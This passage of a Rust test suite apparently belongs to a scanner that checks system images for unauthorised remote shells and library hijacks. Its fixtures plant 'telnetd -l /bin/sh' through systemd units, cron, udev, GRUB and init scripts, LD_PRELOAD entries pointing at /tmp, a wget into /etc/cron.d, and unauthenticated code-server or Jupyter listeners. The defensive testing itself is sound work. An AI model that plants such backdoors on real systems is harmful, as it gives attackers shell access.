        if !line.is_empty() {
            little.file(
                "/boot/grub/grub.cfg",
                0o644,
                format!("linux /vmlinuz {line}\n"),
            );
        }
        little
    };
    let repairs = "/usr/lib/repairs/menu";
    let menu = |line: &str| {
        let little = base(line);
        little
            .file(
                "/usr/lib/systemd/system-generators/repairs",
                0o755,
                format!(
                    "#!/bin/sh\nset -- $(cat /proc/cmdline)\nfor word in \"$@\"; do\n\
                     if [ \"$word\" = \"recovery\" ]; then\n\
                     ln -sf {units}/repairs.service $2/default.target\nfi\ndone\n"
                ),
            )
            .file(
                &format!("{units}/repairs.service"),
                0o644,
                format!("[Service]\nExecStart={repairs}\n"),
            )
            .file(repairs, 0o755, "#!/bin/sh\n/usr/sbin/telnetd -l /bin/sh\n");
        little
    };
    let found = [format!("{repairs}: telnetd")];
    assert_eq!(says(&menu("root=/dev/a ro quiet"), None, REMOTE), ["pass"]);
    assert_eq!(says(&menu("root=/dev/a recovery"), None, REMOTE), found);
    // Without a line nobody knows.
    let unknown = menu("");
    assert_eq!(says(&unknown, None, REMOTE), ["not_answered"]);
    assert!(note(&unknown).contains(repairs), "{}", note(&unknown));

    let unit = |line: &str, condition: &str| {
        let little = base(line);
        little
            .file(
                &format!("{units}/x.service"),
                0o644,
                format!(
                    "[Unit]\nConditionKernelCommandLine={condition}\n\
                     [Service]\nExecStart=/usr/sbin/telnetd -l /bin/sh\n"
                ),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                &format!("{units}/x.service"),
            );
        says(&little, None, REMOTE)
    };
    let found = [format!("{units}/x.service: telnetd")];
    for (line, condition, starts) in [
        ("quiet", "repair", false),
        ("quiet repair", "repair", true),
        ("quiet repair=2", "repair", true),
        ("quiet repair=2", "repair=1", false),
        ("quiet", "!repair", true),
        ("quiet repair", "!repair", false),
        ("", "repair", true),
    ] {
        let answer = unit(line, condition);
        match starts {
            true => assert_eq!(answer, found, "{line} {condition}"),
            false => assert_eq!(answer, ["pass"], "{line} {condition}"),
        }
    }
}

/// The rule about the first program says what comes before it.
#[test]
fn a_shell_in_the_initial_memory_disk_is_said() {
    let little = with_systemd();
    let of_first = |little: &Little| of(&little.look(None), "init-can-start").clone();
    let without = of_first(&little);
    little.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz root=/dev/a rd.break\n",
    );
    let with = of_first(&little);
    assert_eq!(with.outcome, without.outcome);
    let note = with.note.unwrap_or_default();
    assert!(
        note.contains("rd.break") && note.contains("/boot/grub/grub.cfg"),
        "{note}"
    );
}

/// The answer is about the start the kernel's line asks for, and says so.
#[test]
fn another_target_is_said() {
    let little = with_systemd();
    little
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            "[Service]\nExecStart=/usr/sbin/telnetd -l /bin/sh\n",
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/x.service",
            "/usr/lib/systemd/system/x.service",
        )
        .file(
            "/usr/lib/systemd/system/rescue.target",
            0o644,
            "[Unit]\nRequires=sysinit.target\n",
        );
    assert_ne!(says(&little, None, REMOTE), ["pass"]);
    little.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz root=/dev/a single\n",
    );
    assert_eq!(says(&little, None, REMOTE), ["pass"]);
    assert!(
        note(&little).contains("`rescue.target` instead of what is usual"),
        "{}",
        note(&little)
    );
}

/// Whoever can put a file where a library is named that comes before all others
/// has a part in every program that is started so.
#[test]
fn libraries_put_in_front_of_all_others() {
    const PATHS: &str = "library-paths-safe";
    const UNIT: &str = "/usr/lib/systemd/system/x.service";
    let base = || {
        let little = with_systemd();
        little
            .dir("/tmp", 0o1777)
            .dir("/var/tmp", 0o1777)
            .file("/usr/lib/own.so", 0o644, "")
            .file("/usr/bin/go", 0o755, linked().bytes())
            .file("/usr/sbin/cron", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/cron.service",
                0o644,
                "[Service]\nExecStart=/usr/sbin/cron\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/cron.service",
                "/usr/lib/systemd/system/cron.service",
            );
        little
    };
    let unit = |little: &Little, lines: &str| {
        little
            .file(UNIT, 0o644, format!("[Service]\n{lines}\n"))
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                UNIT,
            );
    };
    let script = |little: &Little, lines: &str| {
        little.file(
            "/usr/local/sbin/start-it",
            0o755,
            format!("#!/bin/sh\n{lines}\n"),
        );
        unit(little, "ExecStart=/usr/local/sbin/start-it");
    };
    assert_eq!(says(&base(), None, PATHS), ["pass"]);
    type Put<'p> = &'p dyn Fn(&Little);
    let wrong: &[(&str, Put)] = &[
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/usr/lib/own.so /tmp/x.so\n");
        }),
        ("/etc/environment", &|l| {
            l.file(
                "/etc/environment",
                0o644,
                "LD_LIBRARY_PATH=\"/usr/lib:/tmp/lib\"\n",
            );
        }),
        ("/etc/security/pam_env.conf", &|l| {
            l.file(
                "/etc/security/pam_env.conf",
                0o644,
                "LD_PRELOAD DEFAULT=/var/tmp/x.so\n",
            );
        }),
        ("/etc/environment.d/x.conf", &|l| {
            l.file("/etc/environment.d/x.conf", 0o644, "LD_AUDIT=/tmp/x.so\n");
        }),
        ("/etc/systemd/system.conf", &|l| {
            l.file(
                "/etc/systemd/system.conf",
                0o644,
                "[Manager]\nDefaultEnvironment=A=1 \"LD_LIBRARY_PATH=/tmp\"\n",
            );
        }),
        (UNIT, &|l| {
            unit(
                l,
                "ExecStart=/usr/bin/go\nEnvironment=\"LD_PRELOAD=own.so /tmp/x.so\"",
            )
        }),
        ("/etc/default/x", &|l| {
            unit(l, "ExecStart=/usr/bin/go\nEnvironmentFile=-/etc/default/x");
            l.file("/etc/default/x", 0o644, "LD_AUDIT=/tmp/x.so\n");
        }),
        // Seen from where the service is started.
        (UNIT, &|l| {
            unit(l, "ExecStart=/usr/bin/go\nWorkingDirectory=/tmp\nEnvironment=LD_LIBRARY_PATH=/usr/lib:")
        }),
        ("/usr/local/sbin/start-it", &|l| {
            script(l, "LD_PRELOAD=/tmp/x.so go")
        }),
        ("/usr/local/sbin/start-it", &|l| {
            script(l, "LIB=/tmp\nexport LD_LIBRARY_PATH=$LIB/lib\ngo")
        }),
        ("/etc/cron.d/x", &|l| {
            l.file(
                "/etc/cron.d/x",
                0o644,
                "LD_PRELOAD=/tmp/x.so\n@daily root go\n",
            );
        }),
        ("/boot/grub/grub.cfg", &|l| {
            l.file(
                "/boot/grub/grub.cfg",
                0o644,
                "linux /vmlinuz systemd.setenv=LD_PRELOAD=/tmp/x.so\n",
            );
        }),
        // The kernel gives what it does not know to the first program.
        ("/boot/grub/grub.cfg", &|l| {
            l.file(
                "/boot/grub/grub.cfg",
                0o644,
                "linux /vmlinuz LD_PRELOAD=/tmp/x.so\n",
            );
        }),
        // Not there yet, and somebody can make the place; there, and not root's.
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/tmp/not/there/x.so");
        }),
        ("/etc/ld.so.preload", &|l| {
            l.file("/etc/ld.so.preload", 0o644, "/usr/lib/own.so");
            l.owner("/usr/lib/own.so", 1000, 1000);
        }),
    ];
    for (by, put) in wrong {
        let little = base();
        put(&little);
        assert_eq!(says(&little, None, PATHS), [by.to_string()]);
    }
    let right: &[Put] = &[
        &|l| {
            l.file(
                "/etc/ld.so.preload",
                0o644,
                "# /tmp/x.so\n/usr/lib/own.so own.so /opt/none/x.so\n",
            );
        },
        &|l| {
            l.file(
                "/etc/environment",
                0o644,
                "LD_LIBRARY_PATH=/usr/lib\nOTHER=/tmp\n",
            );
        },
        &|l| {
            unit(
                l,
                "ExecStart=/usr/bin/go\nEnvironment=LD_LIBRARY_PATH=/usr/lib:",
            )
        },
        &|l| {
            unit(l, "ExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\nUnsetEnvironment=LD_PRELOAD")
        },
        // Nobody starts this one.
        &|l| {
            l.file(
                UNIT,
                0o644,
                "[Service]\nExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\n",
            );
        },
        &|l| script(l, "if [ -n \"$LD_PRELOAD\" ]; then go; fi"),
    ];
    for (number, put) in right.iter().enumerate() {
        let little = base();
        put(&little);
        assert_eq!(says(&little, None, PATHS), ["pass"], "{number}");
    }
    // Where the unit asks for something first, it says that too.
    let service = "[Service]\nExecStart=/usr/bin/go\nEnvironment=LD_PRELOAD=/tmp/x.so\n";
    for (asks, is_said) in [("", false), ("[Unit]\nConditionPathExists=/etc/x\n", true)] {
        let little = base();
        unit(&little, "");
        little.file(UNIT, 0o644, format!("{asks}{service}"));
        assert_eq!(says(&little, None, PATHS), [UNIT]);
        assert_eq!(
            why(&little, PATHS).contains("conditions in this unit"),
            is_said
        );
    }
}

/// Accounts that are only made at the first start stand in the report, with
/// what the disk says of them.
#[test]
fn what_the_first_start_makes_is_said() {
    let system = || {
        let little = with_systemd();
        little
            .file("/usr/bin/cloud-init", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                "[Service]\nExecStart=/usr/bin/cloud-init init\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            )
            .file(
                "/etc/cloud/cloud.cfg",
                0o644,
                "users:\n  - default\ndisable_root: true\nssh_pwauth: false\nsystem_info:\n  \
                 default_user:\n    name: ubuntu\n    sudo: [\"ALL=(ALL) NOPASSWD:ALL\"]\n",
            );
        little
    };
    let said = |little: &Little| {
        let seen = crate::look::look(&crate::Look {
            root: &little.path("/"),
            system: None,
            partitions: &[],
            partition_ids: &[],
            beside: &[],
        });
        let limits = seen.limits.into_iter();
        limits
            .filter(|one| one.starts_with("Cloud-init"))
            .collect::<Vec<_>>()
    };
    let little = system();
    let first = said(&little);
    assert_eq!(first.len(), 2, "{first:?}");
    assert!(
        first[0].contains("`ubuntu` when it finds data for this machine"),
        "{first:?}"
    );
    assert!(
        first[0].contains("without being asked for a password"),
        "{first:?}"
    );
    // In one file more: what stands in the last one counts.
    little.file(
        "/etc/cloud/cloud.cfg.d/90-own.cfg",
        0o644,
        "datasource_list: [ NoCloud, None ]\nsystem_info: {default_user: {name: me}}\ndisable_root: false\n",
    );
    let first = said(&little);
    assert!(
        // One file names it, and the other one says what it may do.
        first[0].contains(
            "`me` at the first start (`/etc/cloud/cloud.cfg.d/90-own.cfg` and `/etc/cloud/cloud.cfg`)"
        ),
        "{first:?}"
    );
    assert!(first[2].contains("lets root log in over SSH"), "{first:?}");
    // Which groups it is in, and what becomes of its home.
    little.file(
        "/etc/cloud/cloud.cfg.d/95-more.cfg",
        0o644,
        "system_info: {default_user: {name: me, groups: [users, wheel]}}\n",
    );
    let home = |settings: &str| {
        little.file("/etc/login.defs", 0o644, settings);
        said(&little)[0].contains("Everybody gets into the home that is made for it")
    };
    assert!(!home("UMASK 022\n"));
    little.file("/usr/sbin/useradd", 0o755, linked().bytes());
    assert!(home("#HOME_MODE 0700\nUMASK\t\t022\n"));
    assert!(!home("HOME_MODE\t0700\nUMASK\t\t022\n"));
    assert!(!home("UMASK\t\t077\n"));
    let first = said(&little);
    assert!(
        first[0].contains("`me`, in the groups `users` and `wheel`, at the first start"),
        "{first:?}"
    );
    // One that is there keeps its home and its groups. It gets the rest.
    little.file("/etc/passwd", 0o644, "me:x:1000:1000::/home/me:/bin/sh\n");
    assert_eq!(
        said(&little)[0],
        "Cloud-init changes the account `me`, which is there already, at the first start \
         (`/etc/cloud/cloud.cfg.d/95-more.cfg` and `/etc/cloud/cloud.cfg`), which may then do \
         everything as root without being asked for a password. Its settings have no password for \
         it and no key; what comes from outside is not known."
    );
    // It was switched off, or it was done here.
    for path in [
        "/etc/cloud/cloud-init.disabled",
        "/var/lib/cloud/instance/sem/config_users_groups",
    ] {
        let little = system();
        little.file(path, 0o644, "");
        assert!(said(&little).is_empty(), "{path}");
    }
}

/// A boot loader on a partition that the system never mounts tells the kernel
/// as much as any other.
#[test]
fn a_word_of_a_boot_loader_beside_the_system_starts_something_too() {
    let little = with_systemd();
    little.file(
        "/usr/lib/systemd/system-generators/systemd-run-generator",
        0o755,
        linked().bytes(),
    );
    let boot = Little::new();
    boot.file(
        "/boot/grub/grub.cfg",
        0o644,
        "linux /vmlinuz systemd.run=\"/usr/sbin/telnetd -l /bin/sh\"\n",
    );
    let beside = [crate::look::Beside::read(1, &boot.path("/"), |_| false)];
    let answer = |beside: &[crate::look::Beside]| {
        let seen = crate::look::look(&crate::Look {
            root: &little.path("/"),
            system: None,
            partitions: &[],
            partition_ids: &[],
            beside,
        });
        let rule = of(&seen.rules, REMOTE).clone();
        rule.findings
            .into_iter()
            .map(|one| one.what)
            .collect::<Vec<_>>()
    };
    assert!(answer(&[]).is_empty());
    assert_eq!(
        answer(&beside),
        ["partition 1: /boot/grub/grub.cfg: telnetd"]
    );
}

/// What is taken away at every start is not there when somebody would read it,
/// and a profile nobody reads costs no answer, wherever it comes from.
#[test]
fn files_that_come_and_go_with_the_start() {
    let system = |list: &str| {
        let little = with_systemd();
        little
            .file("/usr/bin/systemd-tmpfiles", 0o755, linked().bytes())
            .file("/usr/sbin/cron", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/x.service",
                0o644,
                "[Service]\nExecStartPre=/usr/bin/systemd-tmpfiles --create --remove\nExecStart=/usr/sbin/cron\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/x.service",
                "/usr/lib/systemd/system/x.service",
            )
            .file("/etc/cron.d/x", 0o644, "@reboot root /usr/sbin/telnetd -l /bin/sh\n")
            .file("/usr/share/greeting/profile.sh", 0o644, "/usr/sbin/telnetd -l /bin/sh\n")
            .file("/usr/lib/tmpfiles.d/x.conf", 0o644, list);
        little
    };
    let there = system("");
    assert_eq!(says(&there, None, REMOTE), ["/etc/cron.d/x: telnetd"]);
    for list in ["r /etc/cron.d/x\n", "R /etc/cron.d\n", "D /etc/cron.d\n"] {
        let gone = system(list);
        assert_eq!(says(&gone, None, REMOTE), ["pass"], "{list}{}", note(&gone));
    }
    // Only an empty directory is taken away like this.
    let stays = system("r /etc/cron.d\n");
    assert_eq!(says(&stays, None, REMOTE), ["/etc/cron.d/x: telnetd"]);
    // All that goes does so before anything is made, and the root never goes.
    for list in [
        "r /etc/cron.d/x\nf /etc/cron.d/x - - - - @reboot root /usr/sbin/telnetd -l /bin/sh\n",
        "R /etc/cron.d/*\nC /etc/cron.d - - - - /usr/share/greeting\n",
        "R /etc/cron.d\nL /etc/cron.d/x - - - - /usr/share/greeting/profile.sh\n",
        "R /\n",
    ] {
        assert_ne!(says(&system(list), None, REMOTE), ["pass"], "{list}");
    }
    // What is read before the lists are gone through has had its turn.
    let udev = system("r /etc/cron.d/x\nr /etc/udev/rules.d/x.rules\n");
    udev.file("/usr/lib/systemd/systemd-udevd", 0o755, linked().bytes())
        .file(
            "/etc/udev/rules.d/x.rules",
            0o644,
            "RUN+=\"/usr/sbin/telnetd -l /bin/sh\"\n",
        )
        .file(
            "/usr/lib/systemd/system/x.service",
            0o644,
            "[Service]\nExecStartPre=/usr/bin/systemd-tmpfiles --create --remove\n\
             ExecStart=/usr/lib/systemd/systemd-udevd\n",
        );
    assert_ne!(says(&udev, None, REMOTE), ["pass"]);
    let greeting = system(
        "r /etc/cron.d/x\nL /etc/profile.d/greeting.sh - - - - ../../usr/share/greeting/profile.sh\n",
    );
    assert_eq!(
        says(&greeting, None, REMOTE),
        ["pass"],
        "{}",
        note(&greeting)
    );
}

/// What is started by the settings of a program that is known, as it was seen
/// from inside of real systems, each with a harmless case beside it.
#[test]
fn what_known_programs_start_by_their_settings() {
    let starts = |little: &Little| -> Vec<String> {
        let startup = crate::facts::startup::Startup::read(&little.tree);
        let line = |one: &crate::facts::startup::Started| {
            let words = one.words.iter().map(|word| crate::text::shown(word));
            let words: Vec<String> = words.collect();
            let when = one.when.text().map(|when| format!(" [{when}]"));
            format!("{}{}", words.join(" "), when.unwrap_or_default())
        };
        startup.started.iter().map(line).collect()
    };
    let units = "/usr/lib/systemd/system";
    let generators = "/usr/lib/systemd/system-generators";
    let with_units = |all: &[&str]| {
        let little = with_systemd();
        for unit in all {
            let says = format!("[Service]\nExecStart=/bin/{unit} %i\n");
            little.file(&format!("{units}/{unit}.service"), 0o644, says);
        }
        for generator in ["systemd-getty-generator", "zram-generator"] {
            little.file(
                &format!("{generators}/{generator}"),
                0o755,
                linked().bytes(),
            );
        }
        little
    };
    let has = |little: &Little, line: &str| starts(little).iter().any(|one| one == line);

    // What checks a disk, lets it grow and mounts it anew, by the fstab.
    let names = [
        "systemd-remount-fs",
        "systemd-fsck-root",
        "systemd-fsck@",
        "systemd-growfs-root",
    ];
    let little = with_units(&names);
    little.file(
        "/etc/fstab",
        0o644,
        "PARTUUID=1 / ext4 rw,x-systemd.growfs 0 1\nLABEL=UEFI /boot/efi vfat umask=0077 0 1\n",
    );
    for line in [
        "/bin/systemd-remount-fs ",
        "/bin/systemd-fsck-root ",
        "/bin/systemd-growfs-root ",
        "/bin/systemd-fsck@ dev-disk-by\\x2dlabel-UEFI",
    ] {
        assert!(has(&little, line), "{line}: {:?}", starts(&little));
    }
    little.file("/etc/fstab", 0o644, "PARTUUID=1 /data ext4 rw 0 0\n");
    assert!(
        !starts(&little).iter().any(|line| line.contains("systemd-")),
        "{:?}",
        starts(&little)
    );

    // One for each encrypted disk, and none for those that wait to be asked.
    let little = with_units(&[]);
    little
        .file(
            "/usr/lib/systemd/systemd-cryptsetup",
            0o755,
            linked().bytes(),
        )
        .file(
            "/usr/lib/systemd/systemd-veritysetup",
            0o755,
            linked().bytes(),
        )
        .file(
            "/etc/crypttab",
            0o644,
            "# name device key options\ndata UUID=1 none luks\nlater /dev/b - noauto\n",
        )
        .file("/etc/veritytab", 0o644, "safe /dev/c /dev/d 00\n");
    for line in [
        "/usr/lib/systemd/systemd-cryptsetup attach data UUID=1 none luks",
        "/usr/lib/systemd/systemd-veritysetup attach safe /dev/c /dev/d 00",
    ] {
        assert!(has(&little, line), "{line}: {:?}", starts(&little));
    }
    assert!(!starts(&little).iter().any(|line| line.contains("later")));

    // A terminal: by the kernel's line, or by the firmware, which may name one.
    let little = with_units(&["serial-getty@"]);
    let perhaps = "/bin/serial-getty@ ttyAMA0 [the firmware names this terminal]";
    assert!(has(&little, perhaps), "{:?}", starts(&little));
    let told = |line: &str| {
        little.file(
            "/boot/grub/grub.cfg",
            0o644,
            format!("linux /vmlinuz {line}\n"),
        );
        starts(&little)
    };
    let by_the_line = told("console=tty1 console=ttyS1,115200");
    assert!(
        by_the_line.contains(&"/bin/serial-getty@ ttyS1".to_string()),
        "{by_the_line:?}"
    );
    assert!(
        !by_the_line.contains(&perhaps.to_string()),
        "{by_the_line:?}"
    );
    let off = told("console=ttyS1 systemd.getty_auto=no");
    assert!(
        !off.iter().any(|line| line.contains("serial-getty")),
        "{off:?}"
    );

    // A disk of compressed memory for each part of a file.
    let little = with_units(&["systemd-zram-setup@"]);
    assert!(!starts(&little).iter().any(|line| line.contains("zram")));
    little.file(
        "/usr/lib/systemd/zram-generator.conf",
        0o644,
        "# x\n[zram0]\nzram-size = 1\n",
    );
    assert!(
        has(&little, "/bin/systemd-zram-setup@ zram0"),
        "{:?}",
        starts(&little)
    );
    // The administrator's own file is taken instead.
    little.file("/etc/systemd/zram-generator.conf", 0o644, "# none\n");
    assert!(!starts(&little).iter().any(|line| line.contains("zram")));

    // OpenWrt's first program and its bus.
    let little = Little::new();
    little
        .file("/sbin/procd", 0o755, linked().bytes())
        .link("/sbin/init", "procd");
    assert!(starts(&little).is_empty());
    little.file("/sbin/ubusd", 0o755, linked().bytes());
    assert_eq!(starts(&little), ["/sbin/ubusd"]);
    // Its `/sbin/init` makes the system ready and becomes the other one, and a
    // terminal is a matter of a third.
    let first = [&linked().bytes()[..], b"\0/sbin/procd\0"].concat();
    little
        .remove("/sbin/init")
        .file("/sbin/init", 0o755, &first)
        .file(
            "/usr/libexec/login.sh",
            0o755,
            "#!/bin/sh\nexec /bin/ash --login\n",
        )
        .file(
            "/etc/inittab",
            0o644,
            "::askconsole:/usr/libexec/login.sh\n",
        );
    let without = starts(&little);
    assert!(without.contains(&"/sbin/procd".to_string()), "{without:?}");
    assert!(
        without.contains(&"/usr/libexec/login.sh".to_string()),
        "{without:?}"
    );
    little.file("/sbin/askfirst", 0o755, linked().bytes());
    let all = starts(&little);
    assert!(
        all.contains(&"/sbin/askfirst /usr/libexec/login.sh".to_string()),
        "{all:?}"
    );
    assert!(
        all.contains(&"exec /bin/ash --login".to_string()),
        "{all:?}"
    );
    // BusyBox asks by itself.
    little
        .file("/bin/busybox", 0o755, linked().bytes())
        .link("/sbin/init", "../bin/busybox");
    assert_eq!(starts(&little), without[2..]);

    // An address by DHCP needs a client, one that is written down does not.
    for (line, client) in [
        ("inet dhcp", true),
        ("inet6 dhcp", true),
        ("inet static", false),
    ] {
        let little = with_units(&["networking"]);
        little
            .file(
                &format!("{units}/networking.service"),
                0o644,
                "[Service]\nExecStart=/sbin/ifup -a\n",
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/networking.service",
                &format!("{units}/networking.service"),
            )
            .file("/sbin/ifup", 0o755, linked().bytes())
            .file("/sbin/dhcpcd", 0o755, linked().bytes())
            .file(
                "/etc/network/interfaces",
                0o644,
                format!("auto eth0\niface eth0 {line}\n"),
            );
        let started = starts(&little);
        let own = started.iter().any(|line| line.starts_with("dhcpcd eth0"));
        assert_eq!(own, client, "{line}: {started:?}");
    }
}

/// The same settings as those the server for logins is found by, with nothing
/// of the kind in them.
#[test]
fn a_name_in_the_settings_of_a_server_is_no_command() {
    for (path, text) in [
        ("/etc/ssh/sshd_config", "#ForceCommand telnetd\nForceCommand internal-sftp\nSubsystem telnetd /usr/bin/true\n"),
        ("/etc/pam.d/sshd", "auth required pam_unix.so telnetd\nsession optional pam_exec.so quiet /usr/bin/true telnetd\n"),
        ("/etc/aliases", "telnetd: root\nroot: telnetd, \"| /usr/bin/true\"\n"),
        ("/etc/rsyslog.conf", "if $programname == \"telnetd\" then /var/log/telnetd.log\n"),
        ("/etc/syslog-ng/syslog-ng.conf", "filter f_x { program(\"telnetd\"); };\n"),
        ("/etc/snmp/snmpd.conf", "extend telnetd /usr/bin/true\nproc telnetd 1\n"),
        ("/etc/dpkg/dpkg.cfg.d/x", "path-exclude=/usr/sbin/telnetd\n"),
        ("/etc/gdm3/PostLogin/Default.sample", "/usr/sbin/telnetd -l /bin/sh\n"),
    ] {
        let little = super::ways::systemd();
        little.file(path, 0o644, text);
        assert_eq!(says(&little, None, REMOTE), ["pass"], "{path}");
    }
}

/// Nobody can know every program and its settings. Where one that a rule looks
/// for stands in a command there, the answer says so.
#[test]
fn a_command_in_settings_nobody_is_known_to_read_is_said() {
    const COMMAND: &str = "start = /usr/sbin/telnetd -l /bin/sh\n";
    let said = |put: &dyn Fn(&Little)| {
        let little = super::ways::systemd();
        put(&little);
        assert_eq!(says(&little, None, REMOTE), ["pass"]);
        note(&little)
    };
    let one = said(&|l| {
        l.file("/etc/own/a.conf", 0o644, COMMAND);
    });
    assert!(
        one.contains("1 file names") && one.contains("`/etc/own/a.conf`"),
        "{one}"
    );
    let several = said(&|l| {
        l.file("/etc/own/a.conf", 0o644, COMMAND)
            .file(
                "/usr/local/etc/hooks/b",
                0o755,
                "#!/bin/sh\ntelnetd -l /bin/sh\n",
            )
            .file("/opt/own/c", 0o644, COMMAND);
    });
    assert!(several.contains("3 files name"), "{several}");
    for (path, text) in [
        (
            "/etc/own/a.conf",
            "# start = /usr/sbin/telnetd -l /bin/sh\n",
        ),
        ("/etc/own/a.conf", "telnet 23/tcp\ntelnetd = no\n"),
        ("/etc/services", "telnet\t\t23/tcp\n"),
        // Who reads these is known, and nothing is switched on by them.
        ("/etc/systemd/system/a.service", COMMAND),
        ("/etc/init.d/a", COMMAND),
        ("/etc/sv/a/run", COMMAND),
        // What a program may do.
        (
            "/etc/selinux/x/contexts/files/file_contexts",
            "/usr/sbin/telnetd -- x\n",
        ),
        ("/etc/apparmor.d/a", "/usr/sbin/telnetd mr,\n"),
        // Not on this disk.
        ("/etc/own/a.conf", "start = /usr/sbin/vsftpd -x\n"),
        // In another place there may be anything.
        ("/usr/share/doc/a", COMMAND),
        ("/srv/a", COMMAND),
    ] {
        let note = said(&|l| {
            l.file(path, 0o644, text);
        });
        assert!(!note.contains("like a command"), "{path}: {note}");
    }
}

/// systemd starts its unit where one asks for a service by name, and the script
/// of that name only where there is none. What a script is not told is empty.
#[test]
fn a_service_asked_for_by_name_is_its_unit() {
    let of = |unit: Option<&str>, asks: &str| {
        let little = starting(
            "/usr/local/sbin/start-it",
            format!("#!/bin/sh\n{asks}\n").as_bytes(),
        );
        little.tools().file(
            "/etc/init.d/y",
            0o755,
            "#!/bin/sh\ncase $1 in start) ;; *) exit;; esac\n[ -z \"$2\" ] && telnetd -l /bin/sh $2\n",
        );
        if let Some(unit) = unit {
            little.file("/usr/lib/systemd/system/y.service", 0o644, unit);
        }
        let rules = little.look(None);
        let rule = of(&rules, REMOTE);
        let found: Vec<String> = rule.findings.iter().map(|one| one.what.clone()).collect();
        assert!(
            !rule
                .findings
                .iter()
                .any(|one| one.why.contains("only where")),
            "{asks}"
        );
        found
    };
    let own = ["/etc/init.d/y: telnetd"];
    for asks in [
        "service y start",
        "invoke-rc.d --quiet y start",
        "/etc/init.d/y start",
    ] {
        assert_eq!(of(None, asks), own, "{asks}");
    }
    let unit = "[Service]\nExecStart=/bin/true\n";
    assert_eq!(of(Some(unit), "service y start"), [""; 0]);
    assert_eq!(of(Some(unit), "/etc/init.d/y start"), own);
    assert_eq!(of(None, "service y stop"), [""; 0]);
}

/// A file that starts something and is written with what nobody knows costs the
/// answer when that is done at the start, and is only said when it is done with
/// the packages.
#[test]
fn what_is_written_with_the_packages_is_only_said() {
    let line = "#!/bin/sh\nwget -O /etc/cron.d/x http://x\n";
    let system = |path: &str| {
        let little = ways::systemd();
        little.tools().file(path, 0o755, line);
        ways::enabled(&little, "ExecStart=/usr/local/sbin/go");
        little
    };
    let hook = "/etc/kernel/postinst.d/x";
    for (path, wanted) in [("/usr/local/sbin/go", "not_answered"), (hook, "pass")] {
        let little = system(path);
        let rules = little.look(None);
        assert_eq!(of(&rules, REMOTE).outcome.as_str(), wanted, "{path}");
        let limits = little.limits().join("\n");
        assert!(
            limits.contains(&format!("`{path}` writes `/etc/cron.d/x`")),
            "{limits}"
        );
    }
}

/// An editor and a notebook in a browser have a terminal in them: whoever gets
/// in has a shell.
#[test]
fn an_editor_and_a_notebook_in_a_browser_give_out_a_shell() {
    let system = |command: &str| {
        let little = good();
        for program in ["code-server", "jupyter", "jupyter-lab", "openvscode-server"] {
            little.file(&format!("/usr/bin/{program}"), 0o755, linked().bytes());
        }
        little.file(
            "/etc/init.d/rcS",
            0o755,
            format!("#!/bin/sh\n{command} &\n"),
        );
        little
    };
    for (command, is_open) in [
        ("code-server --auth none --bind-addr 0.0.0.0:8080", true),
        ("code-server --auth=none --bind-addr=[::]:8080", true),
        ("code-server --auth none --host 0.0.0.0 --port 80", true),
        // By itself it asks for a password, and hears only this machine.
        ("code-server --auth none", false),
        ("code-server --auth none --bind-addr 127.0.0.1:8080", false),
        ("code-server --auth none --bind-addr localhost:8080", false),
        (
            "code-server --auth none --socket /run/x --bind-addr 0.0.0.0:1",
            false,
        ),
        ("code-server --bind-addr 0.0.0.0:8080", true),
        (
            "code-server --bind-addr 0.0.0.0:443 --cert /etc/x.pem",
            false,
        ),
        (
            "code-server --bind-addr 0.0.0.0:443 --cert --auth none",
            true,
        ),
        ("jupyter lab --ip=0.0.0.0 --allow-root", true),
        ("jupyter notebook --ip '*'", true),
        (
            "jupyter-lab --ServerApp.ip=0.0.0.0 --ServerApp.token=",
            true,
        ),
        ("jupyter lab", false),
        ("jupyter lab --ip=localhost", false),
        (
            "jupyter server --ServerApp.ip=0.0.0.0 --ServerApp.certfile=/x.pem",
            false,
        ),
        (
            "jupyter lab --ip=0.0.0.0 --certfile=/x.pem --ServerApp.token=''",
            true,
        ),
        // That one serves nothing.
        ("jupyter nbconvert --ip=0.0.0.0", false),
        (
            "openvscode-server --host 0.0.0.0 --without-connection-token",
            true,
        ),
        ("openvscode-server --without-connection-token", false),
    ] {
        let found = with(&system(command), REMOTE);
        assert_eq!(found[0] != "pass", is_open, "{command}: {found:?}");
        let program = command.split(' ').next().unwrap();
        assert!(
            !is_open || found == [format!("/etc/init.d/rcS: {program}")],
            "{found:?}"
        );
    }
    // The same in the settings of root, who starts it.
    for (command, path, says, is_open) in [
        (
            "code-server",
            "/root/.config/code-server/config.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: none\ncert: false\n",
            true,
        ),
        (
            "code-server --config /etc/code.yaml",
            "/etc/code.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: password\ncert: true\n",
            false,
        ),
        (
            "code-server --bind-addr 127.0.0.1:80",
            "/root/.config/code-server/config.yaml",
            "bind-addr: 0.0.0.0:8080\nauth: none\n",
            false,
        ),
        (
            "jupyter lab",
            "/root/.jupyter/jupyter_server_config.py",
            "c = get_config()\nc.ServerApp.ip = '0.0.0.0'  # all\nc.ServerApp.token = \"\"\n",
            true,
        ),
        (
            "jupyter lab",
            "/etc/jupyter/jupyter_server_config.py",
            "# c.ServerApp.ip = '0.0.0.0'\n",
            false,
        ),
    ] {
        let little = system(command);
        little.file(path, 0o600, says);
        let found = with(&little, REMOTE);
        assert_eq!(found[0] != "pass", is_open, "{command}: {says}: {found:?}");
    }
}

/// The profile of everybody goes through a directory, in the ways in which
/// distributions write that.
#[test]
